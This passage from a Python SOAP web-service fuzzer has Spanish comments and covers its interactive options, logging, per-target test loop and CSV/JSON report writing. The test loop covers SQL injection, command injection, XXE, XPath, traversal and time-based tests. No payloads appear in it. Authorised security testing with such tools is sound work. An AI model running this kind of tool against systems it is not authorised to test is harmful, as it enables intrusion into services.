            args.tags = t_in in ("s", "si", "sí", "y", "yes")
        if args.tags:
            if not args.sqli_file:
                s_in = _prompt("    Archivo .txt de payloads SQLi (vacío = lista por "
                               "defecto): ")
                args.sqli_file = s_in or None
            if not args.type_file:
                ty_in = _prompt("    Archivo .txt de payloads de validación de tipo "
                                "(vacío = lista por defecto): ")
                args.type_file = ty_in or None
        if not args.log:
            default_log = datetime.datetime.now().strftime(
                "soap_fuzzer_%Y%m%d_%H%M%S.log")
            l_in = _prompt(f"  Ruta para guardar el log de ejecución "
                           f"[{default_log}]: ", default_log)
            # Si dan solo un directorio existente, se guarda el log ahí dentro.
            if l_in and os.path.isdir(l_in):
                l_in = os.path.join(l_in, default_log)
            args.log = l_in
        if args.full_log is None:
            fl_in = _prompt("  ¿Registrar un full-log de todos los request/response? "
                            "[s/N]: ", "n").lower()
            if fl_in in ("s", "si", "sí", "y", "yes"):
                args.full_log = "__auto__"
                if not args.full_log_key:
                    ci = _prompt("    ¿Cifrar el full-log con contraseña (AES-256-GCM)? "
                                 "[s/N]: ", "n").lower()
                    if ci in ("s", "si", "sí", "y", "yes"):
                        try:
                            k1 = getpass.getpass("      Contraseña de cifrado: ")
                            k2 = getpass.getpass("      Repite la contraseña: ")
                        except (EOFError, KeyboardInterrupt):
                            k1 = k2 = ""
                        if k1 and k1 == k2:
                            args.full_log_key = k1
                        else:
                            print(C.yellow("      Contraseñas vacías o no coinciden: "
                                           "el full-log quedará solo en Base64."))

    threads = max(1, args.threads)
    interval_s = args.interval / 1000.0
    # Compatibilidad: con 1 hilo y sin intervalo, --delay sigue espaciando peticiones.
    if threads == 1 and not interval_s and args.delay:
        interval_s = args.delay

    print(C.gray(f"\n[*] Métodos a fuzzear: {len(methods)} | "
                 f"payloads traversal: {len(traversal_payloads)} | "
                 f"hilos: {threads} | intervalo: {int(interval_s * 1000)} ms"))

    # ---- Log de ejecución y barra de progreso ----
    log_path = args.log or datetime.datetime.now().strftime(
        "soap_fuzzer_%Y%m%d_%H%M%S.log")
    # Full-log opcional (request+response+severidad). Una clave => cifrado real.
    # Indicar --full-log-key activa el full-log aunque no se pase --full-log.
    if args.full_log_key and args.full_log is None:
        args.full_log = "__auto__"
    full_path = None
    full_crypto = None
    if args.full_log is not None:
        global FULL_CAPTURE
        FULL_CAPTURE = True
        encrypted = bool(args.full_log_key)
        if args.full_log == "__auto__":
            ext = ".full.enc" if encrypted else ".full.b64"
            full_path = os.path.splitext(log_path)[0] + ext
        else:
            full_path = args.full_log
        if encrypted:
            full_crypto = FullCrypto(args.full_log_key)
    elog = ExecLog(log_path, full_path=full_path, full_crypto=full_crypto)
    progress = Progress(enabled=not args.no_progress)
    print(C.gray(f"[*] Log de ejecución: {os.path.abspath(log_path)}"))
    if full_path:
        modo = "cifrado AES-256-GCM + Base64" if full_crypto else "Base64"
        print(C.gray(f"[*] Full-log (req/resp, {modo}): {os.path.abspath(full_path)}"))

    # ---- Payloads de la fase --tags (SQLi y validación de tipo) desde archivo ----
    # (tras el menú, para respetar lo que se haya pedido ahí)
    sqli_payloads = load_lines(args.sqli_file) if args.sqli_file else None
    type_payloads = load_lines(args.type_file) if args.type_file else None
    if args.tags:
        print(C.gray(f"[*] Payloads SQLi: {len(sqli_payloads or DEFAULT_SQLI_PAYLOADS)} | "
                     f"payloads validación de tipo: "
                     f"{len(type_payloads or DEFAULT_TYPE_PAYLOADS)}"))

    # ---- Marcas de tiempo globales ----
    t_start = datetime.datetime.now()
    perf_start = time.perf_counter()

    # ---- Ejecutar cada objetivo ----
    reports: List[dict] = []
    try:
        total = len(targets)
        for idx, (name, req) in enumerate(targets, 1):
            if total > 1:
                print(C.bold(f"\n\n########## [{idx}/{total}] {name} ##########"))
            rep = run(req, methods, args.timeout, args.delay,
                      do_methods=not args.no_methods,
                      do_traversal=not args.no_traversal,
                      proxy=proxy,
                      traversal_payloads=traversal_payloads,
                      threads=threads,
                      interval_s=interval_s,
                      target_name=name,
                      elog=elog,
                      progress=progress,
                      do_cmdi=args.cmdi,
                      cmdi_commands=args.cmdi_cmd,
                      show_low=args.show_low,
                      do_tags=args.tags,
                      tags_only=([t.strip() for t in args.tags_only.split(",") if t.strip()]
                                 if args.tags_only else None),
                      sqli_payloads=sqli_payloads,
                      type_payloads=type_payloads,
                      do_xxe=(not args.no_xxe),
                      do_xpath=args.xpath,
                      do_proto=args.proto,
                      do_struct=args.struct,
                      do_wssec=args.wssec,
                      do_xslt=args.xslt,
                      do_timebased=args.timebased,
                      time_delay=args.time_delay,
                      catalog=catalog)
            reports.append(rep)
    except KeyboardInterrupt:
        print(C.gray("\n[interrumpido]"))

    # ---- Cierre: marcas de tiempo y totales ----
    t_end = datetime.datetime.now()
    duration = time.perf_counter() - perf_start
    total_launched = sum(r["launched"] for r in reports)
    tot = {"critical": sum(r["counts"].get("critical", 0) for r in reports),
           "high": sum(r["counts"]["high"] for r in reports),
           "medium": sum(r["counts"]["medium"] for r in reports),
           "low": sum(r["counts"]["low"] for r in reports)}

    # ---- Resumen final por microservicio ----
    print(C.bold("\n" + "=" * 68))
    print(C.bold("  RESUMEN FINAL POR MICROSERVICIO"))
    print(C.bold("=" * 68))
    print(C.gray(f"  {'MICROSERVICIO':<28} {'CRIT':>5} {'ALTO':>5} {'MEDIO':>6} "
                 f"{'BAJO':>6} {'PAYLOADS':>9}"))
    for r in reports:
        nm = (r["target"][:26] + "..") if len(r["target"]) > 28 else r["target"]
        c = r["counts"]
        print(f"  {nm:<28} "
              f"{C.red(C.bold(str(c.get('critical', 0)))):>5} "
              f"{C.orange(str(c['high'])):>5} "
              f"{C.yellow(str(c['medium'])):>6} "
              f"{C.green(str(c['low'])):>6} "
              f"{r['launched']:>9}")
    print(C.gray("  " + "-" * 66))
    print(f"  {'TOTAL':<28} "
          f"{C.red(C.bold(str(tot['critical']))):>5} "
          f"{C.orange(str(tot['high'])):>5} "
          f"{C.yellow(str(tot['medium'])):>6} "
          f"{C.green(str(tot['low'])):>6} "
          f"{total_launched:>9}")

    # ---- Estadísticas globales de la ejecución ----
    print(C.bold("\n" + "=" * 68))
    print(C.bold("  ESTADÍSTICAS DE EJECUCIÓN"))
    print(C.bold("=" * 68))
    stats = {
        "Fecha/hora inicio": t_start.strftime("%Y-%m-%d %H:%M:%S"),
        "Fecha/hora fin": t_end.strftime("%Y-%m-%d %H:%M:%S"),
        "Duración total": f"{duration:.2f} s ({duration/60:.2f} min)",
        "Microservicios evaluados": len(reports),
        "Payloads/peticiones lanzados": total_launched,
        "Hallazgos CRÍTICA (RCE)": tot["critical"],
        "Hallazgos ALTO": tot["high"],
        "Hallazgos MEDIO": tot["medium"],
        "Hallazgos BAJO": tot["low"],
    }
    for k, v in stats.items():
        print(f"  {k:<30}: {v}")
    print()

    # ---- Resumen de pruebas realizadas (global, por tipo de prueba) ----
    agg_sent: Dict[str, int] = {}
    for r in reports:
        for k, v in r.get("phase_sent", {}).items():
            agg_sent[k] = agg_sent.get(k, 0) + v
    agg_findings = [f for r in reports for f in r.get("findings", [])]
    global_tsum = build_test_summary(agg_sent, agg_findings)
    if global_tsum:
        print(C.bold("=" * 68))
        print(C.bold("  RESUMEN DE PRUEBAS REALIZADAS"))
        print(C.bold("=" * 68))
        print(C.gray(f"  {'TIPO DE PRUEBA':<34} {'PROBADAS':>9} {'EFECTIVAS':>10}"))
        for name, sent, eff in global_tsum:
            linea = f"  {name:<34} {sent:>9} {eff:>10}"
            print(C.red(linea) if eff else C.green(linea))
        print()

    # ---- Cerrar log ----
    elog.footer(stats)
    elog.close()
    print(C.gray(f"[*] Log guardado en: {os.path.abspath(log_path)}"))
    if full_path:
        print(C.gray(f"[*] Full-log (req/resp) en: {os.path.abspath(full_path)}"))

    # ---- Informes CSV / JSON ----
    if not args.no_report:
        stem = os.path.splitext(log_path)[0]
        csv_path = args.csv or (stem + ".csv")
        json_path = args.json_path or (stem + ".json")
        all_findings: List[dict] = []
        for r in reports:
            all_findings.extend(r.get("findings", []))
        _write_report_csv(csv_path, reports, all_findings, tot, total_launched,
                           global_tsum)
        _write_report_json(json_path, stats, reports, all_findings, global_tsum)
        print(C.gray(f"[*] Informe CSV : {os.path.abspath(csv_path)}"))
        print(C.gray(f"[*] Informe JSON: {os.path.abspath(json_path)}"))


def _write_report_csv(path: str, reports: List[dict], findings: List[dict],
                      tot: dict, total_launched: int,
                      test_summary: Optional[List[Tuple[str, int, int]]] = None) -> None:
    """Escribe el informe CSV: resumen por microservicio + detalle de hallazgos."""
    try:
        # utf-8-sig (BOM): Excel reconoce la codificación UTF-8 y muestra bien los
        # acentos y la ñ (sin BOM los abre como Windows-1252 => "cambiÃ³", "numÃ©rico").
        # IMPORTANTE: NO se escribe la directiva 'sep=|'. En varias versiones de
        # Excel, combinar la línea 'sep=' con el BOM hace que Excel IGNORE el BOM y
        # vuelva a leer el archivo como Windows-1252 => reaparece el mojibake en la
        # columna resumen. Solo el BOM garantiza los acentos. El separador sigue
        # siendo pipe '|' (las comas de las respuestas no rompen columnas porque el
        # csv.writer entrecomilla los campos que lo contienen).
        # Aplana cada celda a UNA sola línea: reemplaza saltos de línea (CR/LF) y
        # tabs por un espacio. Sin esto, un cuerpo de respuesta con HTML/XML
        # multilínea (p. ej. una página de error) mete '\n' dentro de la celda y
        # Excel lo pinta como filas separadas aunque el campo vaya entrecomillado.
        def flat(v) -> str:
            return re.sub(r"[\r\n\t\x0b\x0c]+", " ", str(v if v is not None else ""))

        def row(cells):
            w.writerow([flat(c) for c in cells])

        with open(path, "w", encoding="utf-8-sig", newline="") as f:
            w = csv.writer(f, delimiter="|")
            # Sección 1: resumen por microservicio
            row(["# RESUMEN POR MICROSERVICIO"])
            row(["microservicio", "url", "critica", "alto", "medio",
                 "bajo", "payloads"])
            for r in reports:
                c = r["counts"]
                row([r["target"], r["url"], c.get("critical", 0), c["high"],
                     c["medium"], c["low"], r["launched"]])
            row(["TOTAL", "", tot["critical"], tot["high"], tot["medium"],
                 tot["low"], total_launched])
            row([])
            # Sección 1b: resumen de pruebas realizadas (por tipo)
            if test_summary:
                row(["# RESUMEN DE PRUEBAS REALIZADAS"])
                row(["tipo_de_prueba", "probadas", "efectivas"])
                for name, sent, eff in test_summary:
                    row([name, sent, eff])
                row([])
            # Sección 2: detalle de hallazgos
            row(["# DETALLE DE HALLAZGOS"])
            row(["seq", "fecha", "microservicio", "severidad", "Nombre",
                 "dominio", "estandar", "fase", "metodo", "status", "payload",
                 "resumen", "justificacion", "remediacion", "evidencia",
                 "respuesta", "url"])
            for fd in findings:
                row([fd["seq"], fd["fecha"], fd["target"], fd["severidad"],
                     fd.get("nombre", ""), fd.get("dominio", ""), fd.get("estandar", ""),
                     fd["phase"], fd["method"], fd["status"], fd["payload"],
                     fd["summary"], fd["justificacion"], fd["remediacion"],
                     fd["evidencia"], fd.get("respuesta", ""), fd["url"]])
    except OSError as e:
        print(C.yellow(f"[!] No se pudo escribir el CSV '{path}': {e}"))


def _write_report_json(path: str, stats: dict, reports: List[dict],
                       findings: List[dict],
                       test_summary: Optional[List[Tuple[str, int, int]]] = None) -> None:
    """Escribe el informe JSON completo: estadísticas + resumen + hallazgos."""
    data = {
        "estadisticas": stats,
        "resumen_pruebas": [
            {"tipo": name, "probadas": sent, "efectivas": eff}
            for (name, sent, eff) in (test_summary or [])
        ],
        "microservicios": [
            {"microservicio": r["target"], "url": r["url"],
             "counts": r["counts"], "payloads": r["launched"]}
            for r in reports
        ],
        "hallazgos": findings,
    }
    try:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
    except OSError as e:
        print(C.yellow(f"[!] No se pudo escribir el JSON '{path}': {e}"))


if __name__ == "__main__":
    # Manejador de alto nivel: cualquier fallo que impida ejecutar la prueba
    # queda registrado en el log de errores (dir. del script) para troubleshooting.
    try:
        main()
    except KeyboardInterrupt:
        sys.stderr.write("\n[interrumpido]\n")
        sys.exit(130)
    except SystemExit:
        raise  # fatal()/sys.exit ya registraron lo necesario
    except BaseException as e:   # noqa: BLE001 - se re-lanza tras registrar
        fatal(f"La prueba no se pudo ejecutar por un error inesperado: {e}", e)
